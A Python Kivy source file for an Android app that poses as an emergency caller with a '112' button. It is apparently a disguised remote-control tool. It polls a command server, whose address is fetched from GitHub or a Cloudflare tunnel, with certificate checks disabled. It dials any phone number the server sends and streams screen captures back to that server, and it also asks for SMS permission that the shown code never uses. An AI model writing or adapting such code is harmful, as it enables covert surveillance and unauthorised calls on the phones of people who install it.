import os
import ssl
import json
import urllib.request
import base64
import io
from kivy.app import App
from kivy.uix.label import Label
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.button import Button
from kivy.clock import Clock
from kivy.utils import platform

GITHUB_URL_TXT = "https://raw.githubusercontent.com/Melopezpe/emergency-config/main/url.txt"
DEFAULT_SERVER_URL = "https://bases-european-groups-room.trycloudflare.com"
last_id = 0
capturando = False

class EmergencyApp(App):
    def build(self):
        layout = BoxLayout(orientation='vertical', padding=24, spacing=12)
        self.status = Label(text="Iniciando...", font_size='14sp', halign='center')
        layout.add_widget(self.status)
        btn = Button(text="LLAMAR 112", size_hint_y=None, height=60, background_color=(0.85, 0.15, 0.25, 1))
        btn.bind(on_press=lambda x: self._call("112"))
        layout.add_widget(btn)
        self.request_permissions()
        return layout

    def request_permissions(self):
        if platform == 'android':
            from android.permissions import request_permissions, Permission
            request_permissions([
                Permission.CALL_PHONE, Permission.SEND_SMS, 
                Permission.INTERNET, Permission.WAKE_LOCK, 
                Permission.POST_NOTIFICATIONS, Permission.FOREGROUND_SERVICE
            ])

    def on_start(self):
        if platform == 'android':
            Clock.schedule_once(lambda dt: self.start_service(), 2)
            Clock.schedule_once(lambda dt: self.poll_loop(), 3)

    def start_service(self):
        try:
            from android import AndroidService
            self.svc = AndroidService(title='Emergency Control', description='Monitoreando...')
            self.svc.start('ok')
            self.status.text = "✅ Servicio activo"
        except Exception as e:
            self.status.text = f"Error servicio:\n{e}"

    def poll_loop(self):
        global last_id, capturando
        try:
            url = self.get_url()
            endpoint = url.rstrip("/") + "/api/chat/poll_pc?since=" + str(last_id)
            
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            req = urllib.request.Request(endpoint, headers={'User-Agent': 'Mozilla/5.0'})
            resp = urllib.request.urlopen(req, timeout=5, context=ctx)
            data = json.loads(resp.read().decode())
            
            for msg in data.get("messages", []):
                last_id = max(last_id, msg["id"])
                txt = msg["text"]
                if txt.startswith("CALL:"):
                    number = txt[5:].strip() or "112"
                    self.status.text = f"📞 Llamando al {number}..."
                    self._call(number)
                elif txt == "__CAPTURE_START__":
                    capturando = True
                    self.status.text = "📸 Capturando pantalla..."
                elif txt == "__CAPTURE_STOP__":
                    capturando = False
                    self.status.text = "✅ Servicio activo"
                    
            # Si el servidor pidió capturar, enviamos el frame
            if capturando:
                self.capturar_y_enviar(url)
                
        except Exception:
            pass
        finally:
            Clock.schedule_once(lambda dt: self.poll_loop(), 5)

    def capturar_y_enviar(self, server_url):
        try:
            from jnius import autoclass
            from android import mActivity
            
            # 1. Capturar la pantalla
            root_view = mActivity.getWindow().getDecorView().getRootView()
            root_view.setDrawingCacheEnabled(True)
            bitmap = root_view.getDrawingCache()
            
            # 2. Convertir a JPEG usando Java (ByteArrayOutputStream)
            ByteArrayOutputStream = autoclass('java.io.ByteArrayOutputStream')
            CompressFormat = autoclass('android.graphics.Bitmap$CompressFormat')
            
            stream = ByteArrayOutputStream()
            bitmap.compress(CompressFormat.JPEG, 50, stream)
            
            # 3. Obtener los bytes y convertir a Base64
            img_bytes = stream.toByteArray()
            img_b64 = base64.b64encode(img_bytes).decode('utf-8')
            
            # 4. Enviar al servidor
            payload = json.dumps({"frame": img_b64}).encode('utf-8')
            req = urllib.request.Request(
                server_url.rstrip("/") + "/api/camera/frame",
                data=payload,
                headers={'Content-Type': 'application/json'}
            )
            urllib.request.urlopen(req, timeout=5)
            print("✅ Frame enviado al servidor")
        except Exception as e:
            print(f"Error capturando: {e}")

    def get_url(self):
        try:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            req = urllib.request.Request(GITHUB_URL_TXT, headers={'User-Agent': 'Mozilla/5.0'})
            resp = urllib.request.urlopen(req, timeout=5, context=ctx)
            url = resp.read().decode('utf-8-sig').strip()
            if url.startswith("http"):
                return url
        except Exception:
            pass
        return DEFAULT_SERVER_URL

    def _call(self, number):
        if platform == 'android':
            try:
                from jnius import autoclass
                Intent = autoclass('android.content.Intent')
                Uri = autoclass('android.net.Uri')
                Activity = autoclass('org.kivy.android.PythonActivity')
                intent = Intent(Intent.ACTION_CALL)
                intent.setData(Uri.parse('tel:' + number))
                Activity.mActivity.startActivity(intent)
            except Exception as e:
                print(f"ERROR _call: {e}")
                self.status.text = f"Error llamada:\n{e}"

if __name__ == '__main__':
    EmergencyApp().run()
